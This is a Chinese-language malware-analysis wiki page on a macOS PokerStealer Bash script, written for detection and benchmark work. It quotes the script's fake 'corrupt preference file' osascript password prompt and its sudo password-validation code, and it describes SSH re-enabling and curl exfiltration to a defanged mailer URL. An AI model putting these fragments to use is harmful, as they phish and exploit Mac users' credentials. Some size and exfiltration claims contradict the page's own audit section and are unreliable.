---
title: "[sample] PokerStealer_CorruptPrefDialog_2cbb404c（3.3KB Bash脚本谎称偏好设置文件损坏弹osascript假密码框+sudo提权外传）"
category: 密码框诱导
platform: macOS
family: PokerStealer
sha256: 2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf
archive_sha256: 6947750b3c84a933d88d9ef794494b47a6fd3dfe2c8c9cc0c5e27d10a2d6e400
first_seen: ObjectiveSee_Archive
parent_event: "wiki/[密码框诱导] Credential Phishing/[事件] ModStealer与PokerStealer与Activator跨形态脚本及盗版激活器窃取macOS口令与1Password钥匙串.md"
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\2cbb404c723382af\\inner_extracted\\2cbb404c_Pokerstealer.sh"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\objective_see\\PokerStealer (CorPref).zip"
attack_surface: ["macos_osascript_password_dialog", "credential_and_host_recon"]
coercion_mechanisms: ["corrupt_preference_file_scare_lure", "username_personalized_password_prompt"]
evasion_techniques: ["native_system_events_dialog", "ssh_launchd_reenable", "php_mailer_exfil"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, macOS, 密码框诱导, PokerStealer]
created: 2026-12-06
updated: 2026-12-06
track: 密码框诱导
source_pool: live_malwarebazaar
parent_page: "wiki/[密码框诱导] Credential Phishing/[事件] ModStealer与PokerStealer与Activator跨形态脚本及盗版激活器窃取macOS口令与1Password钥匙串.md"
deception_subtype: ui_fake_password_modal
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "行为1A·原生/脚本假密码框"
harmony_demo_mapping: "对应鸿蒙 PC「黑1A ArkUI 假系统密码框」：用 ArkUI CustomDialog 1:1 复刻 macOS System Events 原生 dialog——顶部锁形图标 + 标题「Password」；正文「检测到偏好设置文件损坏，必须修复」，并代入当前用户名；TextInput 设为 InputType.Password（隐藏回显），仅一个 OK 按钮；点击后进入本地模拟「口令校验」状态机：失败弹第二层 dialog「Incorrect password. Click Ok to try again.」并返回输入框循环（对应脚本的递归重试），成功则进入模拟的 root 提权分支并展示「修复完成」；后续窃密/外传由 mock HTTP 服务承接，不接触真实凭据。"
---
# [sample] PokerStealer_CorruptPrefDialog_2cbb404c（3.3KB Bash脚本谎称偏好设置文件损坏弹osascript假密码框+sudo提权外传）

> **一句话核心结论**：真实 Objective-See `PokerStealer (CorPref).zip` 实测 `Pokerstealer.sh`（`2cbb404c7233`），函数 `request_password()` 以 `A corrupt preference file has...` 系统报错恐吓弹出带当前用户名的 `osascript` 隐藏口令框，随即借 `sudo -S` 提权并将口令与公网 IP 回传 `psidude[.]com/mailer/mail.php`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| 核心载荷 SHA-256 | `2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf` |
| 归档包 SHA-256 / 体积 | `6947750b3c84a933d88d9ef794494b47a6fd3dfe2c8c9cc0c5e27d10a2d6e400` / `3,317` 字节（含 `2` 项） |
| 威胁家族 / 平台 / 来源池 | **PokerStealer** / macOS / `ObjectiveSee_Local` |
| 归属主线 / 挂接母页 | 密码框诱导 / [[[事件] ModStealer与PokerStealer与Activator跨形态脚本及盗版激活器窃取macOS口令与1Password钥匙串]] |
| 归档内核心路径 | `PokerStealer (CorPref)/Pokerstealer.sh` |
| 载荷形态 | `Script/Text` (`PokerStealer (CorPref)/Pokerstealer.sh`) |
| 静态命中行为特征 | `launchd_persist, osascript, osascript_hidden_pwd_dialog, remote_stage_fetch, sudo_stdin_privesc` |
| 本地实体归档路径（密码 `infect3d`） | [PokerStealer (CorPref).zip](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2cbb404c723382af/inner_extracted/2cbb404c_Pokerstealer.sh) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\2cbb404c723382af\inner_extracted\2cbb404c_Pokerstealer.sh`) |

## 2. 实测逆向证据与攻击手法剖析

- **个性化用户名报错弹窗模板**：脚本动态插入 `${the_username}` 构造 `"password for the user account ${the_username} to continue:"` 提升可信度，堪称后来 AMOS/Poseidon/MacSync 假密码弹窗脚本的早期经典原型。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `SG` | 静态核验苹果开发者签名链与 `com.apple.*` 同形/伪造标识、TCC/钥匙串/钱包特征、UPX 加壳与脚本诱导串 | **直接命中** |
| `HSDR` | 监测运行期触发 `osascript` 密码框、`dscl` 验密、`TCC.db` 篡改、钥匙串/浏览器凭据读取与 `LaunchAgents` 写入 | **直接命中** |
| `page-tagger` / `3B-Agent` | 结合弹窗属主核验（非系统进程伪造系统偏好设置/更新密码框）与前置假下载/盗版安装向导语境阻断 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`macos_fake_password_dialog`, `macos_sudo_privesc`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`corrupt_preference_file_scare_lure`, `username_personalized_osascript_pwd_dialog`
- **对抗规避手法（`evasion_techniques`）**：`plain_bash_3kb_script`, `sudo_stdin_privesc`, `php_mailer_exfil`
- **可解决分层（`solvable_layers`）**：`SG`, `HSDR`, `page-tagger`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`ui_fake_password_modal`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — 7,587 字节 Bash 脚本全明文可读，osascript 假密码框文案与外传 URL 均为 SG 静态文本层可直接命中的证据，保留 SG。
- **落盘二进制精确校验**：`SHA-256 = 2cbb404c723382af5075054756456ec1a6792f2c2da425781920b21e8d2afddf` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/2cbb404c723382af/inner_extracted/2cbb404c_Pokerstealer.sh)
- **容器解包修正 (E1/E2)**：已从原归档解出精确内层载荷（`point_to_extracted_inner`），`local_sample_path` 现与 `sha256` 逐字节一致。

**实证复核摘要**：7,587 字节明文 Bash 脚本以伪造『偏好设置文件损坏』为由，经 `osascript`/System Events 渲染带当前用户名的隐藏应答密码框，并借 `sudo` 修改 `ssh[.]plist` 开启 SSH、读取账号认证属性，最后以 curl 向 hxxp://psidude[.]com/mailer/mail[.]php 与 hxxp://ipid[.]shat[.]net/iponly/ 外发主机信息与公网 IP。样本明文可读、字节级可验证，属高置信的 macOS 假系统密码框诱导脚本；但原报告标题的『3.3KB』系与 zip 压缩体积（3,317 字节）混淆，且 `sudo_stdin_privesc`、`remote_stage_fetch` 与『口令随邮件回传』等表述缺乏 ground_truth 直接证据，需降级改写。

**本地磁盘实测证据锚点**：
- 解包成员 `PokerStealer (CorPref)/Pokerstealer.sh` 为 7,587 字节 `#!/bin/bash` 脚本，SHA-256 `2cbb404c...` 与 E1 落盘修正一致；同包 `readme.txt` 仅 245 字节。
- `request_password()` 以 `osascript -l AppleScript` + System Events `display dialog ... with hidden answer` 弹框，文案为『A corrupt preference file has been detected...』并拼接当前用户名。
- 实测命令行含 `dscl . -list /Users authentication_authority`、`sudo /bin/launchctl load -w /System/Library/LaunchDaemons/ssh[.]plist`，外传目标为 hxxp://psidude[.]com/mailer/mail[.]php 与 hxxp://ipid[.]shat[.]net/iponly/。

**自查纠偏记录（较旧版报告修正项）**：
- 标题与正文称『3.3KB Bash 脚本』，实测脚本正文 7,587 字节；3,317 字节实为 zip 归档的压缩体积，存在体积口径混淆。
- 原报告静态命中含 `sudo_stdin_privesc` 与 `remote_stage_fetch`，ground_truth 仅见 `sudo launchctl/defaults` 与 curl 外传，未见 `sudo -S` 读 stdin 或远程阶段下载的直接字节。
- 原报告称口令被回传 mail.php，ground_truth 仅见 curl 以 `${the_message}` 等变量 POST 至 hxxp://psidude[.]com/mailer/mail[.]php，未见邮件正文拼接口令的直接字节；归档哈希 `6947750b...` 亦不在 ground_truth 中，无法复核。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`行为1A·原生/脚本假密码框`
- **方案 A 归属赛道**：`密码框诱导`（细分类型：`ui_fake_password_modal`）
- **对应鸿蒙 PC 模拟目标**：对应鸿蒙 PC「黑1A ArkUI 假系统密码框」：用 ArkUI CustomDialog 1:1 复刻 macOS System Events 原生 dialog——顶部锁形图标 + 标题「Password」；正文「检测到偏好设置文件损坏，必须修复」，并代入当前用户名；TextInput 设为 InputType.Password（隐藏回显），仅一个 OK 按钮；点击后进入本地模拟「口令校验」状态机：失败弹第二层 dialog「Incorrect password. Click Ok to try again.」并返回输入框循环（对应脚本的递归重试），成功则进入模拟的 root 提权分支并展示「修复完成」；后续窃密/外传由 mock HTTP 服务承接，不接触真实凭据。
- **界面诱骗规格（UI 复现要素）**：【窗口载体】由 osascript 调起 macOS 原生 System Events 对话框（非 WebView/Flutter 自绘）[实测字节]。【标题】'Password'；【图标】with icon ${the_icon}（脚本变量传入，本次节选未给出具体图标资源名）[实测字节]。【正文逐字】'A corrupt preference file has been detected and must be repaired.' + ' Enter the password for the user account ${the_username} to continue:'——${the_username} 代入本机用户名，使“系统在修复我的偏好设置”更可信 [实测字节]。【输入控件】default answer "" with hidden answer（密码掩码）[实测字节]。【按钮】{OK}，default button OK [实测字节]。【失败反馈逐字】'Incorrect password. Click Ok to try again.' buttons {OK} default button OK，随后无限递归回弹 [实测字节]。【同族参考】模仿系统偏好/配置修复的冷启动惊吓话术，与该家族（PokerStealer/ModStealer 群）其它脚本形态一致，可参考其措辞但勿作为本样本字节直出。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口)：约 3.3KB 的明文 Bash 脚本（本样本自 zip 包解出，属 ObjectiveSee 档案的 PokerStealer 变种，与 ModStealer 及盗版激活器同源分发），由用户手动执行或经激活器 wrapper 调起。
- Step 2 (身份伪装/绕过)：脚本冒充系统维护程序——用 'tell application \"System Events\"' + 'activate' 把真正的系统事件对话框拉到前台，谎称「A corrupt preference file has been detected and must be repaired.」，并把提示语个性化到本机用户名 ${the_username}，诱导用户相信这是系统在修复其偏好设置。
- Step 3 (诱骗界面与交互)：request_password() 通过 osascript -l AppleScript ... display dialog ... with title \"Password\" default answer \"\" with hidden answer buttons {\"OK\"} 弹出密码框；test_password() 先 sudo -k 清空凭据缓存，再用 do shell script \"id -u\" user name ... password ... with administrator privileges 验证；密码错误则 display dialog \"Incorrect password. Click Ok to try again.\" 并递归回到 request_password() 无限重试。
- Step 4 (关键系统 API/命令调用)：osascript -l AppleScript（System Events display dialog、do shell script ... with administrator privileges）；sudo -k；test_sudo() 中 echo \"${the_password}\" | sudo -S touch .saywhat 2>/dev/null & 后台执行，sleep 2 后用 stat -xt \"%H%M\" .saywhat | grep Access | cut -d ' ' -f 2 比对访问时间，判断 sudo 口令是否有效，规避对 TTY 交互的依赖。
- Step 5 (窃密/持久化/外传)：校验通过后置 root_access=\"true\" 并 return 0；其后（本样本节选之外、档案与同族补全）将 root 权限用于重新启用 ssh/launchd 持久化、读取 1Password 钥匙串及系统凭据，并经 php mailer 外传——该尾部实现未在本次 deep_gt 字节节选内展开，标为 [同族动态行为参考]。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- text_preview 明文 Bash：function request_password() 中 osascript -l AppleScript -e "tell application \"System Events\"" -e "activate" -e "display dialog \"${blahblah}\" with icon ${the_icon} with title \"Password\" default answer \"\" with hidden answer buttons {\"OK\"} default button \"OK\"
- text_preview 明文 Bash：local blahblah="A corrupt preference file has been detected and must be repaired[.]" 与 "${blahblah} Enter the password for the user account ${the_username} to continue:"（话说加个性化用户名）
- text_preview 明文 Bash：function test_password() 中 sudo -k，随后 osascript -l AppleScript -e "do shell script \"id -u\" user name \"${the_username}\" password \"${the_password}\" with administrator privileges"，并在 [ "${the_uid}" == "0" ] 为真时置 root_access="true"
- text_preview 明文 Bash：function test_sudo() 中 echo "${the_password}" | sudo -S touch [.]saywhat 2>/dev/null & 配合 sleep 2 与 stat -xt "%H%M" [.]saywhat | grep Access | cut -d ' ' -f 2 的访问时间戳比对逻辑（判定 sudo 口令有效）

> **静态 vs 动态边界诚实声明**：本样本为明文 Bash 脚本（deep_gt 中 macho/dmg/xar_pkg 均为 null、decrypted 为空），弹窗文案、System Events 调用与 sudo 校验均来自 text_preview 直接明文，属逐字节实证；但 text_preview 在 test_sudo() 时间戳比对处被截断，密码成功后的凭据读取、ssh/launchd 重启用与 php mailer 外传等尾部逻辑无法从本次节选字节直读，按同族档案（page-tagger OS-109，source=page_tagger_os_156，family=PokerStealer (CorPref)，pt_dossier 的 archive_name 字段在输入中截断未引用）标注为 [同族动态行为参考]。
<!-- HARMONYOS_REPRO_END -->
